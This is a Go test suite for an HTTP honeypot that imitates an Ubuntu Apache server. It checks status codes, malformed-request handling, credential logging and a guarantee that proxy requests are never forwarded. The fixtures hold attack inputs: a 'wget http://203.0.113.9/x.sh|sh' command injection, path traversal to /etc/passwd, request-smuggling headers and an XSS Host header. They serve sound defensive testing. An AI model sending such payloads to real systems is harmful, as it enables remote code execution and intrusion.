package httppot

import (
	"bufio"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/harshagv/artex-mirage/internal/event"
)

type memSink struct {
	mu  sync.Mutex
	evs []event.Event
}

func (m *memSink) Append(e event.Event) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.evs = append(m.evs, e)
	return nil
}

func (m *memSink) kind(k event.Kind) []event.Event {
	m.mu.Lock()
	defer m.mu.Unlock()
	var out []event.Event
	for _, e := range m.evs {
		if e.Kind == k {
			out = append(out, e)
		}
	}
	return out
}

func (m *memSink) closed(t *testing.T) event.Event {
	t.Helper()
	for end := time.Now().Add(5 * time.Second); time.Now().Before(end); time.Sleep(10 * time.Millisecond) {
		if c := m.kind(event.KindSessionClose); len(c) > 0 {
			return c[0]
		}
	}
	t.Fatal("no close recorded")
	return event.Event{}
}

func start(t *testing.T, cfg Config) (*Emulator, *memSink) {
	t.Helper()
	sink := &memSink{}
	cfg.Sink, cfg.Addr = sink, "127.0.0.1:0"
	e, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- e.Serve(ctx) }()
	<-e.Ready()
	t.Cleanup(func() { cancel(); <-done })
	return e, sink
}

// raw sends bytes and reads one response with net/http's parser, which
// is independent of the emulator's, so the emulator's framing is checked by
// a client that did not write it.
type rawConn struct {
	t *testing.T
	c net.Conn
	r *bufio.Reader
}

func dial(t *testing.T, e *Emulator) *rawConn {
	t.Helper()
	c, err := net.Dial("tcp", e.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { c.Close() })
	_ = c.SetDeadline(time.Now().Add(10 * time.Second))
	return &rawConn{t, c, bufio.NewReader(c)}
}

func (rc *rawConn) send(s string) {
	rc.t.Helper()
	if _, err := io.WriteString(rc.c, s); err != nil {
		rc.t.Fatal(err)
	}
}

func (rc *rawConn) resp(method string) (*http.Response, string) {
	rc.t.Helper()
	r, err := http.ReadResponse(rc.r, &http.Request{Method: method})
	if err != nil {
		rc.t.Fatalf("reading response: %v", err)
	}
	b, err := io.ReadAll(r.Body)
	if err != nil {
		rc.t.Fatalf("reading body: %v", err)
	}
	return r, string(b)
}

func (rc *rawConn) closedByServer() bool {
	_ = rc.c.SetReadDeadline(time.Now().Add(3 * time.Second))
	_, err := rc.r.ReadByte()
	return err == io.EOF
}

func TestTheDefaultSiteLooksLikeUbuntuApache(t *testing.T) {
	e, sink := start(t, Config{})
	c := dial(t, e)
	c.send("GET / HTTP/1.1\r\nHost: 192.0.2.10\r\nUser-Agent: Mozilla/5.0 zgrab/0.x\r\n\r\n")
	r, body := c.resp("GET")
	if r.StatusCode != 200 || r.Header.Get("Server") != "Apache/2.4.52 (Ubuntu)" {
		t.Fatalf("status %d server %q", r.StatusCode, r.Header.Get("Server"))
	}
	if !strings.Contains(body, "Apache2 Ubuntu Default Page") || r.ContentLength != int64(len(body)) {
		t.Errorf("body (%d bytes, Content-Length %d)", len(body), r.ContentLength)
	}
	for _, h := range []string{"Date", "Last-Modified", "ETag", "Accept-Ranges", "Keep-Alive"} {
		if r.Header.Get(h) == "" {
			t.Errorf("missing %s", h)
		}
	}
	if r.Close {
		t.Error("HTTP/1.1 should keep the connection alive")
	}

	// The same connection serves the next request: HEAD has headers only.
	c.send("HEAD /index.html HTTP/1.1\r\nHost: 192.0.2.10\r\n\r\n")
	r, body = c.resp("HEAD")
	if r.StatusCode != 200 || body != "" || r.ContentLength != int64(len(defaultPage)) {
		t.Errorf("HEAD: %d, body %q, length %d", r.StatusCode, body, r.ContentLength)
	}

	c.send("GET /wp-login.php HTTP/1.1\r\nHost: 192.0.2.10:8080\r\nConnection: close\r\n\r\n")
	r, body = c.resp("GET")
	if r.StatusCode != 404 || !strings.Contains(body, "<address>Apache/2.4.52 (Ubuntu) Server at 192.0.2.10 Port ") ||
		r.Header.Get("Content-Type") != "text/html; charset=iso-8859-1" || !r.Close {
		t.Errorf("404: %d %q close=%v\n%s", r.StatusCode, r.Header.Get("Content-Type"), r.Close, body)
	}
	if !c.closedByServer() {
		t.Error("Connection: close was not honoured")
	}
	if got := sink.closed(t).Detail["reason"]; got != "server_close" {
		t.Errorf("close reason %q", got)
	}

	in := sink.kind(event.KindSessionInput)
	if len(in) != 3 {
		t.Fatalf("%d requests recorded, want 3", len(in))
	}
	d := in[0].Detail
	if d["method"] != "GET" || d["target"] != "/" || d["status"] != "200" || d["header.user-agent"] != "Mozilla/5.0 zgrab/0.x" || d["version"] != "HTTP/1.1" {
		t.Errorf("record: %v", d)
	}
	if in[2].Detail["target"] != "/wp-login.php" || in[2].Detail["status"] != "404" {
		t.Errorf("record: %v", in[2].Detail)
	}
	if in[0].Service != Service {
		t.Errorf("service %q", in[0].Service)
	}
}

func TestStatusesFollowApache(t *testing.T) {
	e, _ := start(t, Config{})
	cases := []struct {
		req    string
		status int
		allow  bool
	}{
		{"POST / HTTP/1.1\r\nHost: h\r\nContent-Length: 0\r\n\r\n", 405, true},
		{"OPTIONS * HTTP/1.1\r\nHost: h\r\n\r\n", 200, true},
		{"OPTIONS / HTTP/1.1\r\nHost: h\r\n\r\n", 200, true},
		{"TRACE / HTTP/1.1\r\nHost: h\r\n\r\n", 405, true}, // TraceEnable Off
		{"BREW / HTTP/1.1\r\nHost: h\r\n\r\n", 501, false},
		{"GET /server-status HTTP/1.1\r\nHost: h\r\n\r\n", 403, false},
		{"GET /icons/../index.html HTTP/1.1\r\nHost: h\r\n\r\n", 200, false},
		{"GET /%2e%2e/%2e%2e/etc/passwd HTTP/1.1\r\nHost: h\r\n\r\n", 400, false},
		{"GET /cgi-bin/..%2f..%2fbin/sh HTTP/1.1\r\nHost: h\r\n\r\n", 404, false}, // AllowEncodedSlashes Off
		{"GET /a%zz HTTP/1.1\r\nHost: h\r\n\r\n", 400, false},
		{"GET /?q=../../../etc/passwd HTTP/1.1\r\nHost: h\r\n\r\n", 200, false},
		{"GET relative HTTP/1.1\r\nHost: h\r\n\r\n", 400, false},
	}
	for _, tc := range cases {
		c := dial(t, e)
		c.send(tc.req)
		r, _ := c.resp(strings.Fields(tc.req)[0])
		if r.StatusCode != tc.status {
			t.Errorf("%q: %d, want %d", strings.SplitN(tc.req, "\r\n", 2)[0], r.StatusCode, tc.status)
		}
		if tc.allow && r.Header.Get("Allow") != "GET,POST,OPTIONS,HEAD" {
			t.Errorf("%q: Allow %q", strings.SplitN(tc.req, "\r\n", 2)[0], r.Header.Get("Allow"))
		}
	}
}

func TestMalformedRequestsAreRefusedAndRecorded(t *testing.T) {
	e, sink := start(t, Config{})
	cases := []struct {
		req    string
		status int
		reason string
	}{
		{"GET / HTTP/1.1\nHost: h\n\n", 400, "request_line_bare_lf"},
		{"GET / HTTP/1.1\r\n\r\n", 400, "host_missing_or_invalid"},
		{"GET / HTTP/1.1\r\nHost: a\r\nHost: b\r\n\r\n", 400, "host_missing_or_invalid"},
		{"GET / HTTP/2.0\r\nHost: h\r\n\r\n", 505, "version_unsupported"},
		{"GET / HTTP/1.1 extra\r\nHost: h\r\n\r\n", 400, "request_line_malformed"},
		{"POST / \r\n", 400, "request_line_malformed"}, // found by FuzzReadRequest
		{"GET / HTTP/1.1\r\nHost: h\r\n folded\r\n\r\n", 400, "obsolete_line_folding"},
		{"GET / HTTP/1.1\r\nHost: h\r\nBad Header: x\r\n\r\n", 400, "header_malformed"},
		{"GET /" + strings.Repeat("a", maxRequestLine) + " HTTP/1.1\r\nHost: h\r\n\r\n", 414, "request_line_too_long"},
		{"GET / HTTP/1.1\r\nHost: h\r\nX: " + strings.Repeat("b", maxFieldSize) + "\r\n\r\n", 400, "header_too_long"},
		// Request smuggling's shape: both framings. Refused, not guessed.
		{"POST / HTTP/1.1\r\nHost: h\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n", 400, "transfer_encoding_and_content_length"},
		{"POST / HTTP/1.1\r\nHost: h\r\nContent-Length: 4\r\nContent-Length: 5\r\n\r\nabcde", 400, "content_length_conflict"},
		{"POST / HTTP/1.1\r\nHost: h\r\nContent-Length: +4\r\n\r\nabcd", 400, "content_length_invalid"},
		{"POST / HTTP/1.1\r\nHost: h\r\nTransfer-Encoding: gzip, chunked\r\n\r\n", 501, "transfer_encoding_unsupported"},
		{"POST / HTTP/1.1\r\nHost: h\r\nTransfer-Encoding: chunked\r\n\r\nzz\r\n", 400, "chunk_size_invalid"},
	}
	for _, tc := range cases {
		c := dial(t, e)
		c.send(tc.req)
		r, body := c.resp("GET")
		if r.StatusCode != tc.status || !r.Close {
			t.Errorf("%s: %d close=%v, want %d and close", tc.reason, r.StatusCode, r.Close, tc.status)
		}
		if !strings.Contains(body, "Apache/2.4.52 (Ubuntu) Server at") {
			t.Errorf("%s: not an Apache error page", tc.reason)
		}
	}
	var got []string
	for _, ev := range sink.kind(event.KindProtocolError) {
		got = append(got, ev.Detail["error"])
	}
	for _, tc := range cases {
		found := false
		for _, g := range got {
			found = found || g == tc.reason
		}
		if !found {
			t.Errorf("no protocol_error with error %q (got %v)", tc.reason, got)
		}
	}
	if n := len(sink.kind(event.KindSessionInput)); n != 0 {
		t.Errorf("%d malformed requests were recorded as served", n)
	}
}

func TestErrorPagesEscapeTheAttackersText(t *testing.T) {
	e, _ := start(t, Config{})
	c := dial(t, e)
	c.send("GET /x HTTP/1.1\r\nHost: <script>alert(1)</script>\r\n\r\n")
	r, _ := c.resp("GET")
	if r.StatusCode != 400 {
		t.Fatalf("a Host with a slash: %d, want 400", r.StatusCode)
	}

	c = dial(t, e)
	c.send("GET /x HTTP/1.1\r\nHost: <b>x\"y'z&<i>\r\n\r\n")
	r, body := c.resp("GET")
	if r.StatusCode != 404 || strings.Contains(body, "<b>") || !strings.Contains(body, "Server at &lt;b&gt;x&#34;y&#39;z&amp;&lt;i&gt; Port") {
		t.Errorf("Host reflected unescaped:\n%s", body)
	}
	c = dial(t, e)
	c.send("PUT<x> / HTTP/1.1\r\nHost: h\r\n\r\n")
	r, body = c.resp("GET")
	if r.StatusCode != 400 || strings.Contains(body, "<x>") {
		t.Errorf("method reflected: %d\n%s", r.StatusCode, body)
	}
}

func TestBodiesAreHashedAndBounded(t *testing.T) {
	e, sink := start(t, Config{MaxBodyBytes: 4096})
	payload := "cmd=" + strings.Repeat("A", 2000) + ";wget http://203.0.113.9/x.sh|sh"
	sum := sha256.Sum256([]byte(payload))
	c := dial(t, e)
	c.send(fmt.Sprintf("POST /cgi-bin/luci HTTP/1.1\r\nHost: h\r\nContent-Length: %d\r\n\r\n%s", len(payload), payload))
	if r, _ := c.resp("POST"); r.StatusCode != 404 {
		t.Errorf("POST to a missing path: %d", r.StatusCode)
	}
	// Chunked, with an extension and a trailer.
	c.send("POST /a HTTP/1.1\r\nHost: h\r\nTransfer-Encoding: chunked\r\n\r\n5;ext=1\r\nhello\r\n6\r\n world\r\n0\r\nX-Trailer: t\r\n\r\n")
	if r, _ := c.resp("POST"); r.StatusCode != 404 {
		t.Errorf("chunked: %d", r.StatusCode)
	}
	in := sink.kind(event.KindSessionInput)
	if len(in) != 2 {
		t.Fatalf("%d requests", len(in))
	}
	d := in[0].Detail
	if d["body_sha256"] != hex.EncodeToString(sum[:]) || d["body_bytes"] != strconv.Itoa(len(payload)) || len(d["body"]) != recordBody {
		t.Errorf("body record: sha %s bytes %s prefix %d", d["body_sha256"], d["body_bytes"], len(d["body"]))
	}
	hello := sha256.Sum256([]byte("hello world"))
	if in[1].Detail["body_sha256"] != hex.EncodeToString(hello[:]) || in[1].Detail["body"] != "hello world" {
		t.Errorf("chunked record: %v", in[1].Detail)
	}

	// Past the cap: 413, closed, recorded with the truncation said.
	c = dial(t, e)
	c.send(fmt.Sprintf("POST / HTTP/1.1\r\nHost: h\r\nContent-Length: %d\r\n\r\n%s", 10000, strings.Repeat("B", 10000)))
	if r, _ := c.resp("POST"); r.StatusCode != 413 || !r.Close {
		t.Errorf("oversized: %d", r.StatusCode)
	}
	c = dial(t, e)
	c.send("POST / HTTP/1.1\r\nHost: h\r\nTransfer-Encoding: chunked\r\n\r\n2000\r\n" + strings.Repeat("C", 0x2000) + "\r\n0\r\n\r\n")
	if r, _ := c.resp("POST"); r.StatusCode != 413 {
		t.Errorf("oversized chunked: %d", r.StatusCode)
	}
	big := 0
	for _, ev := range sink.kind(event.KindProtocolError) {
		if ev.Detail["error"] == "body_too_large" {
			big++
			if ev.Detail["body_truncated"] != "true" || ev.Detail["body_bytes"] != "4096" {
				t.Errorf("413 record: %v", ev.Detail)
			}
		}
	}
	if big != 2 {
		t.Errorf("%d body_too_large records, want 2", big)
	}
}

func TestBasicAuthIsALoginAttempt(t *testing.T) {
	e, sink := start(t, Config{})
	c := dial(t, e)
	c.send("GET /manager/html HTTP/1.1\r\nHost: h\r\nAuthorization: Basic dG9tY2F0OnMzY3JldA==\r\n\r\n")
	if r, _ := c.resp("GET"); r.StatusCode != 404 {
		t.Errorf("status %d", r.StatusCode)
	}
	c.send("GET / HTTP/1.1\r\nHost: h\r\nAuthorization: Basic !!notbase64\r\n\r\n")
	c.resp("GET")
	a := sink.kind(event.KindAuthAttempt)
	if len(a) != 2 {
		t.Fatalf("%d auth records", len(a))
	}
	if d := a[0].Detail; d["user"] != "tomcat" || d["password"] != "s3cret" || d["accepted"] != "false" || d["scheme"] != "http-basic" {
		t.Errorf("auth: %v", d)
	}
	if d := a[1].Detail; d["malformed"] != "true" || d["credentials_raw"] != "!!notbase64" {
		t.Errorf("malformed auth: %v", d)
	}
}

// TestNothingIsEverForwarded is the proxy-safety guarantee: a request for
// another host is answered here, recorded as a proxy attempt, and the host
// it names is never connected to.
func TestNothingIsEverForwarded(t *testing.T) {
	trap, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer trap.Close()
	dialled := make(chan struct{}, 8)
	go func() {
		for {
			c, err := trap.Accept()
			if err != nil {
				return
			}
			c.Close()
			dialled <- struct{}{}
		}
	}()
	target := trap.Addr().String()

	e, sink := start(t, Config{})
	c := dial(t, e)
	c.send("GET http://" + target + "/ HTTP/1.1\r\nHost: " + target + "\r\n\r\n")
	if r, body := c.resp("GET"); r.StatusCode != 200 || !strings.Contains(body, "Apache2 Ubuntu Default Page") {
		t.Errorf("absolute URI: %d, want the local site", r.StatusCode)
	}
	c.send("GET https://" + target + "/admin HTTP/1.1\r\nHost: " + target + "\r\n\r\n")
	if r, _ := c.resp("GET"); r.StatusCode != 404 {
		t.Errorf("absolute https URI: %d", r.StatusCode)
	}
	c.send("CONNECT " + target + " HTTP/1.1\r\nHost: " + target + "\r\n\r\n")
	if r, _ := c.resp("CONNECT"); r.StatusCode != 405 {
		t.Errorf("CONNECT: %d", r.StatusCode)
	}

	select {
	case <-dialled:
		t.Fatal("the emulator connected to the host a request named")
	case <-time.After(500 * time.Millisecond):
	}
	var proxies []string
	for _, ev := range sink.kind(event.KindRequestDenied) {
		if ev.Detail["reason"] == "http_proxy_request" {
			proxies = append(proxies, ev.Detail["method"])
		}
	}
	if strings.Join(proxies, ",") != "GET,GET,CONNECT" {
		t.Errorf("proxy records: %v", proxies)
	}
}

type testSite struct{ got Visit }

func (s *testSite) Answer(v Visit) *Page {
	s.got = v
	switch v.Path {
	case "/moved":
		return &Page{Status: 301, Location: "http://" + v.Host + "/moved/"}
	case "/no":
		return &Page{Status: 405}
	case "/own":
		return &Page{Status: 404, Own: true, Body: "mine", Type: "text/plain"}
	case "/file":
		return &Page{Status: 200, Body: "data", Header: []string{"X-A: b"}, Gave: "a/b", Records: []Record{{event.KindAuthAttempt, map[string]string{"user": strings.Repeat("u", 5000)}}}}
	}
	return nil
}

// A site answers for its pages. The rest stays Apache's.
func TestASite(t *testing.T) {
	site := &testSite{}
	e, sink := start(t, Config{Site: site})
	ask := func(req string) (*http.Response, string) {
		rc := dial(t, e)
		rc.send(req)
		return rc.resp(strings.Fields(req)[0])
	}
	for _, c := range []struct {
		path   string
		status int
		body   string
	}{
		{"/", 404, "was not found on this server"}, {"/index.html", 404, "was not found"}, {"/other", 404, "was not found"}, {"/server-status", 403, "permission"},
		{"/moved?x", 301, `href="http://h&lt;:81/moved/"`}, {"/no", 405, "GET is not allowed"}, {"/own", 404, "mine"}, {"/file", 200, "data"},
	} {
		r, body := ask("GET " + c.path + " HTTP/1.1\r\nHost: h<:81\r\nConnection: close\r\n\r\n")
		if r.StatusCode != c.status || !strings.Contains(body, c.body) {
			t.Errorf("%s: %d %q", c.path, r.StatusCode, body)
		}
		if _, typed := r.Header["Content-Type"]; typed != (c.path != "/file") || r.Header.Get("Vary") != "" || (r.Header.Get("Allow") != "") != (c.status == 405) {
			t.Errorf("%s: %v", c.path, r.Header)
		}
	}
	if a := sink.kind(event.KindAuthAttempt); len(a) != 1 || len(a[0].Detail["user"]) != recordValue {
		t.Errorf("the site's record: %v", a)
	}
	in := sink.kind(event.KindSessionInput)
	if d := in[len(in)-1].Detail; d["gave"] != "a/b" || d["status"] != "200" {
		t.Errorf("record: %v", d)
	}
	ask("POST /a%2eb/?q HTTP/1.1\r\nHost: h:81\r\nCookie: c=d\r\nContent-Type: t\r\nContent-Length: 2\r\n\r\nxy")
	_, port, _ := net.SplitHostPort(e.Addr().String())
	if want := (Visit{Method: "POST", Path: "/a.b", Dir: true, Cookie: "c=d", ContentType: "t", Body: "xy", Host: "h:81", HostName: "h", Port: port}); site.got != want {
		t.Errorf("the site is told %+v", site.got)
	}
	ask("GET /a HTTP/1.0\r\n\r\n")
	if site.got.Host != "srv-prod-01" || site.got.Dir {
		t.Errorf("without a Host: %+v", site.got)
	}
}

func TestKeepAliveLimits(t *testing.T) {
	e, sink := start(t, Config{MaxKeepAliveRequests: 2, KeepAliveTimeout: 200 * time.Millisecond})
	c := dial(t, e)
	c.send("GET / HTTP/1.1\r\nHost: h\r\n\r\n")
	if r, _ := c.resp("GET"); r.Header.Get("Keep-Alive") != "timeout=0, max=2" || r.Close {
		t.Errorf("first: Keep-Alive %q close=%v", r.Header.Get("Keep-Alive"), r.Close)
	}
	c.send("GET / HTTP/1.1\r\nHost: h\r\n\r\n")
	if r, _ := c.resp("GET"); !r.Close {
		t.Error("the last allowed request did not close")
	}
	if !c.closedByServer() {
		t.Error("not closed after MaxKeepAliveRequests")
	}

	// Idle past KeepAliveTimeout after a request: closed as keepalive_timeout.
	e2, sink2 := start(t, Config{KeepAliveTimeout: 150 * time.Millisecond})
	c2 := dial(t, e2)
	c2.send("GET / HTTP/1.1\r\nHost: h\r\n\r\n")
	c2.resp("GET")
	if !c2.closedByServer() {
		t.Error("idle keep-alive connection stayed open")
	}
	if got := sink2.closed(t).Detail["reason"]; got != "keepalive_timeout" {
		t.Errorf("idle close reason %q", got)
	}
	_ = sink

	// HTTP/1.0 closes unless asked to keep alive; HTTP/0.9 gets a bare body.
	c3 := dial(t, e2)
	c3.send("GET / HTTP/1.0\r\n\r\n")
	if r, _ := c3.resp("GET"); !r.Close || r.StatusCode != 200 {
		t.Errorf("1.0: close=%v status %d", r.Close, r.StatusCode)
	}
	c4 := dial(t, e2)
	c4.send("GET /\r\n")
	b, _ := io.ReadAll(c4.r)
	if !strings.HasPrefix(string(b), "<!DOCTYPE html") {
		t.Errorf("0.9: %.40q", b)
	}
}

func TestFirstRequestTimeout(t *testing.T) {
	e, sink := start(t, Config{FirstRequestTimeout: 150 * time.Millisecond})
	c := dial(t, e)
	c.send("GET / HT") // a slowloris: never finishes
	if !c.closedByServer() {
		t.Error("an unfinished request held the connection")
	}
	if got := sink.closed(t).Detail["reason"]; got != "deadline" {
		t.Errorf("reason %q", got)
	}
}

func TestLimits(t *testing.T) {
	if _, err := New(Config{Addr: "127.0.0.1:0", MaxBodyBytes: -1}); err == nil {
		t.Error("negative MaxBodyBytes accepted")
	}
	e, sink := start(t, Config{MaxInputBytes: 2048})
	c := dial(t, e)
	for i := 0; i < 100; i++ {
		if _, err := io.WriteString(c.c, "GET / HTTP/1.1\r\nHost: h\r\n\r\n"); err != nil {
			break
		}
	}
	_, _ = io.Copy(io.Discard, c.r)
	if got := sink.closed(t).Detail["reason"]; got != "session_input_budget_exhausted" {
		t.Errorf("reason %q, want the input budget", got)
	}
	e2, sink2 := start(t, Config{})
	c2 := dial(t, e2)
	c2.send(strings.Repeat("\r\n", maxBlankLines+2))
	if r, _ := c2.resp("GET"); r.StatusCode != 400 {
		t.Errorf("blank lines: %d", r.StatusCode)
	}
	_ = sink2
	c3 := dial(t, e2)
	var b strings.Builder
	b.WriteString("GET / HTTP/1.1\r\nHost: h\r\n")
	for i := 0; i <= maxFields; i++ {
		fmt.Fprintf(&b, "X-%d: v\r\n", i)
	}
	b.WriteString("\r\n")
	c3.send(b.String())
	if r, _ := c3.resp("GET"); r.StatusCode != 400 {
		t.Errorf("too many headers: %d", r.StatusCode)
	}
}

func FuzzReadRequest(f *testing.F) {
	for _, s := range []string{
		"GET / HTTP/1.1\r\nHost: h\r\n\r\n",
		"POST / HTTP/1.1\r\nHost: h\r\nContent-Length: 3\r\n\r\nabc",
		"POST / HTTP/1.1\r\nHost: h\r\nTransfer-Encoding: chunked\r\n\r\n3;x\r\nabc\r\n0\r\nT: 1\r\n\r\n",
		"GET /\r\n",
		"GET /%2e%2e/%2fx?y HTTP/1.0\r\n\r\n",
	} {
		f.Add([]byte(s))
	}
	f.Fuzz(func(t *testing.T, in []byte) {
		req, err := readRequest(bufio.NewReader(strings.NewReader(string(in))), 1024)
		if err == nil {
			if req.bodyLen > 1024 || len(req.bodyPrefix) > recordBody || req.method == "" {
				t.Fatalf("bounds broken: %+v", req)
			}
			if req.version == "" && req.method != "GET" {
				t.Fatalf("0.9 with %q", req.method)
			}
			p, status := normalise(req.target)
			if status == 0 && (!strings.HasPrefix(p, "/") || strings.Contains(p, "/../") || strings.HasSuffix(p, "/..")) {
				if strings.HasPrefix(req.target, "/") {
					t.Fatalf("normalise(%q) = %q", req.target, p)
				}
			}
		}
	})
}
